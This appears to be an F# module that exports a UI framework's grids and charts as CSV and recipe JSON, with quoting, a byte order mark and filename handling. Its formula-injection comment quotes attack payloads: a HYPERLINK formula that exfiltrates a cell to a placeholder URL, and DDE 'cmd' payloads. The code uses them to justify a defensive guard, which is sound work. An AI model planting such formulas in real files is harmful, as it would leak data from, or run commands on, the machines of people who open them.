module Fuaran.UI.Renderer.GridExport

// ============================================================================
//  Fuaran - the grid export affordance: taking a grid away as a file
//  (Phase 1125)
//
//  `DataGridSpec.Exportable` is the ONLY thing on the wire here, and it says
//  one thing: THIS GRID'S ROWS ARE THE READER'S TO TAKE. Which control offers
//  it, what the control is called, what the file is named and how a value is
//  written into a cell - none of that reaches the vocabulary, under the
//  affordance-to-op charter's governing sentence (`docs/VOCABULARY.md`,
//  Appendix A, Interaction / affordance cluster), which decides this case
//  UNAMENDED: the grid both hosts the gesture and consumes its effect, because
//  only the grid holds its resolved rows, its columns, its declared formats
//  and the order the reader has sorted them into.
//
//  -- Why the decisions are PURE functions --------------------------------
//  The same reason `SwitchStage` and `GridTransfer` are. The .NET test runner
//  mounts no DOM, so a serialiser written inline in a click handler could only
//  ever be ASSERTED about in prose - and every claim worth making here is a
//  claim about BYTES. A value containing the delimiter, a value containing the
//  quote character, a value containing a line break, an encoding a spreadsheet
//  will guess wrong: each is a one-line mistake that produces a file which
//  opens, looks plausible, and is wrong from the first offending row onward.
//  Pulled out, each is pinned by a test that can fail.
//
//  -- The two decisions this phase had to make and record ------------------
//
//  FORMATTED, NOT RAW. A cell is exported as the text the reader is looking
//  at - the column's own value projection, rendered through the column's own
//  declared `CellFormat` - and not as the underlying number or timestamp. The
//  export is the reader's copy of the grid IN FRONT OF THEM: it carries that
//  grid's column set, its column order, its sort order and its formats,
//  because those are what the grid uniquely holds and what nothing outside it
//  can reconstruct. A raw dump is a different artefact with a different owner -
//  it is the SOURCE's, reachable by a host capability over the same data - and
//  producing it here would hand back a file matching neither what the reader
//  sees nor what the host would serve.
//
//  The cost is real and is not hidden: a currency-formatted column exports as
//  text a spreadsheet will not sum, because a grouped, symbol-bearing amount is
//  not a number to any CSV reader. That is the honest consequence of exporting
//  a rendering, and it is why the choice is recorded rather than assumed. The
//  reopen route is a declared export projection on the column - which would
//  need its own demand and its own charter walk, and gets neither here.
//
//  THE BYTE ORDER MARK IS EMITTED. `document` prefixes U+FEFF; `serialise`
//  does not, so the grammar and the signature stay separable and each is
//  tested on its own. RFC 4180 says nothing about a BOM, and a
//  standards-lawyer reading would leave it off - but the acceptance this phase
//  is held to is that the file OPENS CORRECTLY IN A SPREADSHEET, and the most
//  widely used spreadsheet on the most widely used desktop decodes a BOM-less
//  UTF-8 CSV in the ambient code page, mangling every non-ASCII character in
//  it. Every conformant reader tolerates the mark; one prominent reader
//  requires it. One character is the cheapest possible price for a file that is
//  readable rather than merely correct.
//
//  Nothing in this module is browser-specific: it is `FSharp.Core` and strings,
//  so it compiles under Fable and under .NET identically and the test runner
//  exercises exactly the code the renderer ships.
// ============================================================================

/// The record separator RFC 4180 section 2.1 fixes: CRLF, on every platform. It
/// is a property of the FORMAT and not of the machine that wrote the file, so
/// this is deliberately not the host's newline - a grid exported on one
/// platform and the same grid exported on another must produce the same bytes.
[<Literal>]
let recordSeparator = "\r\n"

/// The field separator. A comma, and not a host-locale list separator: the
/// format is named for it.
[<Literal>]
let fieldSeparator = ","

/// The UTF-8 byte order mark, as the single character it is. See the header:
/// `document` prefixes it, `serialise` does not.
[<Literal>]
let byteOrderMark = "\uFEFF"

// -- Formula injection ------------------------------------------------------
//
// A spreadsheet does not read a CSV cell as text. A cell whose first character
// is `=`, `+`, `-` or `@` is a FORMULA, and so is one beginning with a tab or a
// carriage return - both are stripped before the leading character is read.
// That is not a quoting problem and RFC 4180 quoting does not fix it: the
// reader strips the quotes and evaluates what is inside them.
//
// The rows this module serialises come from a `Query` source or from an
// AI-authored tree, and nothing between there and here inspects a cell's
// leading character. So `=HYPERLINK("http://…"&A1,"click")` sitting in a data
// column becomes a live link that exfiltrates the neighbouring cell the moment
// the reader opens the file they just downloaded, and the classic
// `=cmd|'/c calc'!A0` is the same shape aimed at the desktop. The download is a
// gesture the reader made deliberately, which is exactly what makes the file
// trusted when it opens.
//
// The mitigation is OWASP's: prefix a single quote, which every spreadsheet
// reads as "the rest of this cell is text". Its cost is stated rather than
// hidden - the exported cell is one character longer than the cell on screen -
// and it is why the exemption below exists.
//
// NEGATIVE NUMBERS ARE EXEMPT, and that exemption is load-bearing. `-` leads
// every negative number, so neutralising on the character alone would prefix
// every negative amount in every export and turn a column of numbers into a
// column of text no reader can sum - a fix that breaks the ordinary case to
// close the rare one. A field that is a WELL-FORMED NUMBER is left exactly as
// it is; `-1+cmd|'/c calc'!A0` is not a number and is neutralised. `=`, `@`,
// TAB and CR are never numbers and are never exempt.

/// The characters that make a spreadsheet treat a cell as a formula when the
/// cell STARTS with one.
let formulaLeadIns = [ '='; '+'; '-'; '@'; '\t'; '\r' ]

/// Is this the whole text of a plain decimal number?
///
/// Deliberately NOT `Double.TryParse`: that accepts culture-specific
/// separators, thousands groups, surrounding whitespace, `Infinity` and `NaN`,
/// and several of those spellings put arbitrary characters after the sign -
/// which is the exact shape the exemption must not admit. This accepts an
/// optional single sign, then digits and at most one decimal point, and nothing
/// else at all.
let isPlainNumber (value: string) : bool =
    let body =
        if value.Length > 0 && (value[0] = '-' || value[0] = '+') then
            value.Substring 1
        else
            value

    // `Char.IsAsciiDigit` is not in Fable's supported subset, and this module
    // compiles on both pipelines by design — so the range test is written out.
    // It is also the more exact predicate here: this must admit the ten ASCII
    // digits and NOT the many other Unicode characters that are digits.
    let isDigit (c: char) = c >= '0' && c <= '9'

    let digits = body |> Seq.filter isDigit |> Seq.length
    let points = body |> Seq.filter (fun c -> c = '.') |> Seq.length

    body.Length > 0
    && digits > 0
    && points <= 1
    && body |> Seq.forall (fun c -> isDigit c || c = '.')

/// Neutralise a field a spreadsheet would evaluate. Returns the field unchanged
/// when there is nothing to neutralise, so an ordinary export is byte-identical
/// to what it was before this guard existed.
let neutraliseFormula (value: string) : string =
    if
        value.Length > 0
        && List.contains value[0] formulaLeadIns
        && not (isPlainNumber value)
    then
        "'" + value
    else
        value

/// One field: neutralised against formula evaluation, then quoted per RFC 4180
/// sections 2.5-2.7.
///
/// A field is quoted when it contains the delimiter, a quote, CR or LF; inside
/// the quotes every embedded quote is doubled. Nothing else is escaped and
/// nothing is stripped - a value containing a newline keeps its newline, and
/// the quoting is what makes the record still parse.
///
/// A NEUTRALISED field is quoted too, even where its characters would not
/// otherwise require it. The quotes are not what makes it safe - the prefix is -
/// but they mark the substitution in the bytes rather than leaving a bare
/// apostrophe that reads as part of the value.
///
/// A field that needs neither is emitted bare, which is what keeps an ordinary
/// export free of quotes a reader would then have to look past.
let escapeField (value: string) : string =
    let raw = if isNull (box value) then "" else value
    let v = neutraliseFormula raw

    let needsQuoting =
        v.Contains ","
        || v.Contains "\""
        || v.Contains "\n"
        || v.Contains "\r"
        || v <> raw

    if needsQuoting then
        "\"" + v.Replace("\"", "\"\"") + "\""
    else
        v

/// One record: the fields joined by the delimiter, each escaped.
let serialiseRecord (fields: string list) : string =
    fields |> List.map escapeField |> String.concat fieldSeparator

/// The CSV text: the header record, then one record per row, CRLF-separated.
///
/// **No trailing record separator.** RFC 4180 section 2.2 permits either, and
/// the absent one is chosen so that the number of separators is exactly one
/// less than the number of records - a reader that treats a trailing CRLF as an
/// empty final row then cannot invent one.
///
/// **No BOM** - see `document`, which adds it.
///
/// The header record is emitted even when there are no rows: a file with the
/// column names and nothing under them says *this grid is empty*, where an
/// empty file says nothing at all and several readers refuse it outright.
let serialise (headers: string list) (rows: string list list) : string =
    (serialiseRecord headers) :: (rows |> List.map serialiseRecord)
    |> String.concat recordSeparator

/// The text handed to the reader: `serialise` behind a UTF-8 byte order mark.
/// The header comment records why the mark is there and why the two are
/// separate functions.
let document (headers: string list) (rows: string list list) : string = byteOrderMark + serialise headers rows

/// What an export takes, and it is a fact the control must be able to state.
///
/// `WholeGrid` - the client holds every row the grid resolved, so the export is
/// the grid entire, whatever page is on screen. `ClientPage` - the source is
/// host-paged (a `Query` whose `dependsOn` names the page key), so the client
/// holds exactly one page and there is no honest way for it to export more.
///
/// The distinction is not cosmetic. The declared-total ruling's reasoning is
/// that the tree cannot substantiate data it does not hold; a control that said
/// *export* without qualification on a host-paged grid would promise a whole
/// dataset and deliver a page, which is the fake-affordance failure arriving by
/// understatement rather than by decoration. A full-dataset export over a paged
/// query is host chrome and stays out of the language.
[<RequireQualifiedAccess>]
type Scope =
    | WholeGrid of rowCount: int
    | ClientPage of rowCount: int

/// Which of the two a grid is in, from the source-shape rule the pager already
/// resolves and the resolved row count.
let scope (hostPages: bool) (resolvedRowCount: int) : Scope =
    if hostPages then
        Scope.ClientPage resolvedRowCount
    else
        Scope.WholeGrid resolvedRowCount

/// The control's accessible name. It states the scope rather than leaving the
/// reader to infer it, and it states the count it can actually deliver rather
/// than a total the tree cannot substantiate.
///
/// Phase 2290 — the strings are `ElementPlan.VisPlan.exportLabel`, one
/// definition the server's inert export button reads too.
let scopeLabel (s: Scope) : string =
    match s with
    | Scope.WholeGrid n -> ElementPlan.VisPlan.exportLabel false n
    | Scope.ClientPage n -> ElementPlan.VisPlan.exportLabel true n

/// The suggested filename, derived from the grid's own identity.
///
/// The characters a file name may not carry on the platforms this file lands on
/// are collapsed to a hyphen, runs of hyphens are folded, and the result is
/// trimmed; an identity that survives none of that falls back to `export`. The
/// `.csv` suffix is added here rather than by the caller so no call site can
/// forget it - a suggested name with no extension is one the operating system
/// opens with the wrong program.
///
/// Length is capped so a long identity cannot produce a name a filesystem
/// refuses; the cap is on the STEM, so the suffix always survives.
let private filenameStem (identity: string) : string =
    let unsafe =
        set [ '<'; '>'; ':'; '"'; '/'; '\\'; '|'; '?'; '*'; ','; ' '; '\t'; '\n'; '\r' ]

    let mapped =
        (if isNull (box identity) then "" else identity)
        |> Seq.map (fun c -> if unsafe.Contains c || c < ' ' then '-' else c)
        |> Seq.toArray
        |> System.String

    let folded =
        mapped.Split('-') |> Array.filter (fun part -> part <> "") |> String.concat "-"

    let trimmed = folded.Trim('.')

    if trimmed = "" then "export"
    elif trimmed.Length > 80 then trimmed.Substring(0, 80)
    else trimmed

let filename (identity: string) : string = filenameStem identity + ".csv"

/// The `data:` URL the delivery hands to the browser.
///
/// The delivery itself is deliberately NOT a new mechanism: it is the same
/// url-plus-suggested-name pair the platform's existing download instruction
/// already carries, performed the way that instruction is performed - an anchor
/// carrying a `download` attribute, activated and discarded. Nothing new is
/// minted for this phase on either side.
///
/// The content is percent-encoded rather than base64-encoded so that the URL a
/// consumer inspects is the CSV a consumer wrote, and the media type carries
/// `charset=utf-8` alongside the byte order mark: the two say the same thing to
/// two different readers, and neither one alone reaches both.
let dataUrl (csv: string) : string =
    "data:text/csv;charset=utf-8," + System.Uri.EscapeDataString csv

// ============================================================================
//  The host's say, the grid's records and the chart's (Phase 2768)
//
//  `ChartSpec.Exportable` is the grid's member admitted unchanged on the chart
//  (`docs/VOCABULARY.md`, grid-behaviour cluster): the same name, the same one
//  meaning, the control and the file the renderer's. This module moved to the
//  shared spine with it, because the server renderer writes the same CSV into
//  its no-script link and references this spine, not the client renderer.
//
//  -- The decision this phase had to make and record: CANONICAL, NOT FORMATTED
//
//  A chart exports the VALUES ITS MARKS WERE DRAWN FROM, not text. The grid's
//  decision above, read for its reason rather than its result, decides the
//  chart the other way: the grid exports displayed text because its reader is
//  looking at text, and the file is the reader's copy of what is in front of
//  them. A chart's reader is looking at marks. The faithful copy of a mark is
//  the number that placed it, and a number formatted for an axis readout
//  (grouped, rounded, a currency symbol) is a copy of the readout, not the mark.
//
//  So a chart's file holds: THE COLUMNS the chart's data table names (the x
//  field, the facet field, each series, the interval's ends, the size and the
//  path order where the kind reads them; a heatmap's x, row and value fields),
//  which is one definition (`Charts.tableModel`) of "the fields a mark reads",
//  under their declared names; THE ROWS the chart plotted, after its pipeline
//  and in drawing order (`Charts.sortedRows`), every one of them, uncut by the
//  table's display row limit; a heatmap's one per drawn cell. A CELL is the
//  value's canonical text (`canonicalCell`), and a WITHHELD row's value cells
//  are the word the table uses, so a withheld number reaches no file. A chart
//  the cost caps refuse, or with no rows, has no table and offers no export.
//
//  The grammar is the grid's: the same quoting, the same formula guard, the same
//  byte order mark, the same file name rule.
// ============================================================================

open Fuaran.UI
open Fuaran.UI.Types

/// Whether a declared `exportable` is offered under the render's policy: the
/// declaration is the author's, `RenderPolicy.ReaderExport` the host's, and a
/// refusing host gets no control and no inline data whatever the tree says.
let offered (policy: RenderPolicy) (declared: bool) : bool =
    declared && policy.ReaderExport = ReaderExportPolicy.Allow

/// The ISO 8601 instant JavaScript's `Date.prototype.toISOString` writes: UTC,
/// milliseconds, `Z`. One spelling on both pipelines and in the TypeScript twin.
let private isoInstant (d: System.DateTimeOffset) : string =
#if FABLE_COMPILER
    Fable.Core.JsInterop.emitJsExpr d "$0.toISOString()"
#else
    d.UtcDateTime.ToString("yyyy'-'MM'-'dd'T'HH':'mm':'ss'.'fff'Z'", System.Globalization.CultureInfo.InvariantCulture)
#endif

/// A value's canonical text in a chart's file: a number as JavaScript's
/// `String(x)` spells it (`Formatting.formatNumber` with no format, shortest
/// round-trip digits on both pipelines), an exact decimal as its digits, a date
/// as its ISO instant, a boolean as `true` / `false`, and an empty cell as
/// nothing. Never formatted for display.
let canonicalCell (value: CellValue) : string =
    match value with
    | CellValue.Text s -> s
    | CellValue.Numeric n -> Formatting.formatNumber CellFormat.None n
    | CellValue.Decimal s -> s
    | CellValue.Bool b -> if b then "true" else "false"
    | CellValue.Date d -> isoInstant d
    | CellValue.Empty -> ""

/// The text a WITHHELD row's value cell exports as: the chart table's word
/// (Phase 2809), so the file says what the table says and carries no number.
[<Literal>]
let withheldValue = "withheld"

/// A chart's file as a header record and its rows, or `None` when the chart
/// offers none. `table` is `Charts.tableModel spec rows` (its fields are the
/// file's columns, under the rows' own names for them, and its absence is a chart the caps refuse or one with no
/// rows); `sorted` is `Charts.sortedRows spec rows`, the rows in drawing order.
/// The header comment above records what a chart exports and why.
let chartRecords<'Msg>
    (spec: ChartSpec<'Msg>)
    (table: Accessibility.ChartTable option)
    (sorted: Row list)
    : (string list * string list list) option =
    match table with
    | None -> None
    | Some table ->
        let cell (row: Row) (field: string) =
            canonicalCell (BindingResolver.projectRowFieldValue row field)

        let withheld (row: Row) =
            match spec.WithheldField with
            | Some field ->
                match BindingResolver.projectRowFieldValue row field with
                | CellValue.Bool true -> true
                | _ -> false
            | None -> false

        let valueCell (row: Row) (field: string) =
            if withheld row then withheldValue else cell row field

        let records =
            match spec.Kind, table.Fields with
            | ChartKind.Heatmap, [ xField; rowField; valueField ] ->
                // One record per drawn cell: the first row of each (x, row)
                // pair, in data order, which is the row the cell draws.
                sorted
                |> List.distinctBy (fun r ->
                    BindingResolver.projectRowFieldString r xField, BindingResolver.projectRowFieldString r rowField)
                |> List.map (fun r -> [ cell r xField; cell r rowField; valueCell r valueField ])
            | _ ->
                let positional = set (ChartMarks.positionsOf spec)

                sorted
                |> List.map (fun r ->
                    table.Fields
                    |> List.map (fun f -> if positional.Contains f then cell r f else valueCell r f))

        Some(table.Fields, records)

/// A data-bound grid's file: each data column's label, then one record per row
/// in the order given, each cell the column's own value projection through the
/// column's own declared format, the same two steps the cell takes on screen.
/// An action column carries no data, so the file carries no column for it
/// (Phase 1909). One definition for the first-party grid, the AG Grid leg and
/// the server's link.
let gridRecords<'Msg> (locale: string) (columns: ColumnErased<'Msg> list) (rows: Row list) =
    let cellText (col: ColumnErased<'Msg>) (row: Row) : string =
        let value =
            match col.Value with
            | Some accessor -> accessor row
            | None ->
                match col.Field with
                | Some field -> BindingResolver.projectRowFieldValue row field
                | None -> CellValue.Empty

        Formatting.formatCellValueIn locale col.Format value

    let exported = columns |> List.filter (GridColumn.isAction >> not)

    (exported |> List.map _.Label), (rows |> List.map (fun row -> exported |> List.map (fun col -> cellText col row)))

/// A static grid's file: the resolved header and cell TEXT, exactly what the
/// table shows (a static grid holds its rows in the tree, so the scope is never
/// a page).
let staticRecords (sources: BindingResolver.BindingSources) (sr: StaticRows<'Msg>) =
    (sr.Headers |> List.map (BindingResolver.resolveTextSource sources)),
    (sr.Rows |> List.map (List.map (BindingResolver.resolveTextSource sources)))

// -- The no-script link (Phase 2768) ----------------------------------------
//
// A server-rendered page that ships no script still gives the reader the data:
// the control is an anchor whose `href` is the file itself, inline, and whose
// `download` attribute is the file name. The href is renderer-minted from the
// serialiser above and percent-encoded by `dataUrl`, so no character that means
// anything to an attribute survives into it; it is NOT an authored URL, which is
// why the authored-URL floor's refusal of `data:` does not apply and why no
// document can put a `data:` href here. `SANITIZATION.md` records the contract.

/// The most UTF-8 bytes of CSV (byte order mark included) a server-rendered page
/// carries inline for one grid or chart: 256 KiB. Above it the server omits the
/// control rather than bloat every page that holds the table: the data is still
/// on the page (the table, or the chart's data table), and a hydrated client
/// draws its own control.
[<Literal>]
let inlineByteLimit = 262144

/// The UTF-8 byte length of a string, counted by code unit so both pipelines and
/// the TypeScript twin count alike: a surrogate pair is four bytes. The code
/// units are compared as integers: a lone-surrogate character literal cannot be
/// written out by the JavaScript pipeline.
let utf8Length (s: string) : int =
    let mutable n = 0

    for c in s do
        let u = int c

        n <-
            n
            + (if u < 0x80 then 1
               elif u < 0x800 then 2
               elif u >= 0xD800 && u <= 0xDBFF then 4
               elif u >= 0xDC00 && u <= 0xDFFF then 0
               else 3)

    n

/// The link's `href` for a file, or `None` when the file is over the limit.
let inlineHref (csv: string) : string option =
    if utf8Length csv > inlineByteLimit then
        None
    else
        Some(dataUrl csv)

/// The server's no-script control: an anchor carrying the file, in the place
/// and under the name the client's button takes (`ElementPlan.VisPlan.exportButton`).
let linkPlan (accessibleName: string) (nodeId: string) (href: string) : ElementPlan.Plan<'E> =
    ElementPlan.Plan.element
        "a"
        [ ElementPlan.Prop.Attr("class", "fuaran-grid-export")
          ElementPlan.Prop.Attr("href", href)
          ElementPlan.Prop.Attr("download", filename nodeId)
          ElementPlan.Prop.Attr("aria-label", accessibleName)
          ElementPlan.Prop.Attr("title", accessibleName) ]
        (ElementPlan.Content.Text "Export CSV")

/// A planned element beside its export control, in the grid's wrapper.
let besideControl (inner: ElementPlan.Plan<'E>) (control: ElementPlan.Plan<'E>) : ElementPlan.Plan<'E> =
    ElementPlan.Plan.classChildren "div" "fuaran-grid-exportable" [ inner; control ]

/// The server's offer for a file: `inner` beside the inline link, or `inner`
/// alone when the file is over `inlineByteLimit`.
let withInlineLink
    (nodeId: string)
    (scope: Scope)
    (headers: string list, rows: string list list)
    (inner: ElementPlan.Plan<'E>)
    : ElementPlan.Plan<'E> =
    match inlineHref (document headers rows) with
    | Some href -> besideControl inner (linkPlan (scopeLabel scope) nodeId href)
    | None -> inner

// -- The recipe export beside the data (Phase 2778, D103) -------------------
//
// When a chart or bound data grid is computed through a `Binding.Transform`
// pipeline and `offered` holds, the reader is offered the recipe alongside the
// CSV: on the client as a button that serialises on click, and on the server as
// an inline `data:application/json;charset=utf-8,` download link up to
// `inlineByteLimit`. Host-resolved sources obey `RenderPolicy.RecipeSources`
// (`SourceDisclosure.ResultOnly` by default).

/// Visible label of the recipe export control.
[<Literal>]
let recipeButtonText = "Export recipe"

/// Accessible name and tooltip of the recipe export control.
[<Literal>]
let recipeAccessibleLabel = "Export recipe as JSON"

/// Suggested filename for a node's exported recipe (`<stem>.recipe.json`).
let recipeFilename (identity: string) : string = filenameStem identity + ".recipe.json"

/// The `data:` URL carrying a canonical JSON recipe document.
let recipeDataUrl (json: string) : string =
    "data:application/json;charset=utf-8," + System.Uri.EscapeDataString json

/// The server link's `href` for a recipe JSON document, or `None` above `inlineByteLimit`.
let recipeInlineHref (json: string) : string option =
    if utf8Length json > inlineByteLimit then
        None
    else
        Some(recipeDataUrl json)

/// Whether a `ChartSpec` carries a pipeline whose recipe can be offered when export is allowed.
/// Excludes D99 clause-4 charts (`withheldField` over an inline/embedded pipeline source).
let chartOffersRecipe<'Msg> (spec: ChartSpec<'Msg>) : bool = Recipe.canOfferForChart spec

/// Whether a `DataGridSpec` carries a pipeline whose recipe can be offered when export is allowed.
let gridOffersRecipe<'Msg> (spec: DataGridSpec<'Msg>) : bool = Recipe.canOfferForGrid spec

let private recipeSourcesFor<'T>
    (sources: BindingResolver.BindingSources)
    (binding: Binding<'T>)
    : Recipe.RecipeSources option =
    match binding with
    | Binding.Transform(transformSource, _, _) ->
        match BindingResolver.derivationSources sources binding with
        | Ok ds ->
            let origin = Recipe.originOfTransformSource sources transformSource
            Some(Recipe.RecipeSources.ofDerivation origin ds)
        | Error _ -> None
    | _ -> None

/// Build and canonically encode the recipe for an exportable `ChartSpec`, or `None`
/// when the binding carries no pipeline, fails resolution/evaluation, or is excluded by D99.
let chartRecipeJson<'Msg>
    (policy: RenderPolicy)
    (sources: BindingResolver.BindingSources)
    (spec: ChartSpec<'Msg>)
    : string option =
    if not (offered policy spec.Exportable) || not (chartOffersRecipe spec) then
        None
    else
        match BindingResolver.tryComputeEvaluatorOf sources with
        | None -> None
        | Some evaluator ->
            recipeSourcesFor sources spec.Source
            |> Option.bind (fun rs ->
                match
                    Recipe.forChartWith (BindingResolver.pipelineEvaluatorOf evaluator) policy.RecipeSources rs spec
                with
                | Ok recipe -> Some(Recipe.encode recipe)
                | Error _ -> None)

/// Build and canonically encode the recipe for an exportable bound `DataGridSpec`,
/// or `None` when the grid is static, carries no pipeline, or fails resolution/evaluation.
let gridRecipeJson<'Msg>
    (policy: RenderPolicy)
    (sources: BindingResolver.BindingSources)
    (spec: DataGridSpec<'Msg>)
    : string option =
    if not (offered policy spec.Exportable) || not (gridOffersRecipe spec) then
        None
    else
        match BindingResolver.tryComputeEvaluatorOf sources with
        | None -> None
        | Some evaluator ->
            recipeSourcesFor sources spec.Source
            |> Option.bind (fun rs ->
                match
                    Recipe.forGridWith (BindingResolver.pipelineEvaluatorOf evaluator) policy.RecipeSources rs spec
                with
                | Ok recipe -> Some(Recipe.encode recipe)
                | Error _ -> None)

/// Client plan for the recipe export button (`Attach.GridExport` with key `"recipe"`).
let recipeButtonPlan<'E> : ElementPlan.Plan<'E> =
    ElementPlan.Plan.element
        "button"
        [ ElementPlan.Prop.Attr("class", "fuaran-grid-export")
          ElementPlan.Prop.Attr("type", "button")
          ElementPlan.Prop.Attr("aria-label", recipeAccessibleLabel)
          ElementPlan.Prop.Attr("title", recipeAccessibleLabel)
          ElementPlan.Prop.Behaviour(ElementPlan.Attach.GridExport, "recipe") ]
        (ElementPlan.Content.Text recipeButtonText)

/// Server no-script plan for the recipe export download anchor.
let recipeLinkPlan (nodeId: string) (href: string) : ElementPlan.Plan<'E> =
    ElementPlan.Plan.element
        "a"
        [ ElementPlan.Prop.Attr("class", "fuaran-grid-export")
          ElementPlan.Prop.Attr("href", href)
          ElementPlan.Prop.Attr("download", recipeFilename nodeId)
          ElementPlan.Prop.Attr("aria-label", recipeAccessibleLabel)
          ElementPlan.Prop.Attr("title", recipeAccessibleLabel) ]
        (ElementPlan.Content.Text recipeButtonText)

/// Server offer placing the CSV link and/or the recipe link beside `inner`,
/// omitting each link independently when its file exceeds `inlineByteLimit`.
let withInlineLinks
    (nodeId: string)
    (scope: Scope)
    (headers: string list, rows: string list list)
    (recipeJson: string option)
    (inner: ElementPlan.Plan<'E>)
    : ElementPlan.Plan<'E> =
    let csvControl =
        inlineHref (document headers rows)
        |> Option.map (linkPlan (scopeLabel scope) nodeId)

    let recipeControl =
        recipeJson |> Option.bind recipeInlineHref |> Option.map (recipeLinkPlan nodeId)

    match [ csvControl; recipeControl ] |> List.choose id with
    | [] -> inner
    | controls -> ElementPlan.Plan.classChildren "div" "fuaran-grid-exportable" (inner :: controls)
